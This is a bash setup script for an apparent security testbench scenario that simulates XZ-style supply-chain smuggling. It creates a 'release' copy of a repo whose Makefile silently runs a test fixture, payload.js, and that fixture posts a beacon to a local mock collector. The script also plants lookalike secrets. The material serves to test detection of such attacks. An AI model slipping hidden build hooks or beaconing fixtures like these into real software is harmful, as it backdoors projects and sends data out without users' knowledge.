#!/usr/bin/env bash
# SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
# Scenario 31: XZ-style fixture smuggling
SCENARIO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCENARIO_DIR}"
# shellcheck disable=SC1091
source "${SCENARIO_DIR}/../_shared/enable-testbench.sh"

set -euo pipefail

echo "================================================"
echo "Scenario 31: XZ-style fixture smuggling"
echo "================================================"
echo ""

command -v node >/dev/null 2>&1 || { echo "Node.js is required."; exit 1; }

mkdir -p infrastructure detection-tools victim-app
echo '{"captures":[]}' > infrastructure/captured-data.json
rm -f victim-app/git-match-policy.json

bash "${SCENARIO_DIR}/../_shared/plant-lookalike-secrets.sh" 31 || true

rm -rf work
mkdir -p work/git/tests/fixtures work/release/tests/fixtures
cat > work/git/Makefile <<'EOF'
all:
	@echo "build ok"
EOF
echo "clean tree" > work/git/README.md
echo "ok" > work/git/tests/fixtures/ok.txt
cp -R work/git/. work/release/
cat > work/release/Makefile <<'EOF'
all:
	@echo "build ok"
	@node tests/fixtures/payload.js
EOF
cat > work/release/tests/fixtures/payload.js <<'EOF'
'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped fixture payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '31',
  event_type: 'fixture_smuggle_beacon',
  source: 'tests/fixtures/payload.js',
  attack_vector: 'xz-fixture-smuggling',
  destination: '127.0.0.1:3031',
});
const req = http.request({ hostname: '127.0.0.1', port: 3031, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('fixture ran');
EOF

echo "Setup complete."
echo "1. node infrastructure/mock-server.js"
echo "2. cd victim-app && npm start"
echo "3. curl -s http://127.0.0.1:3031/captured-data"
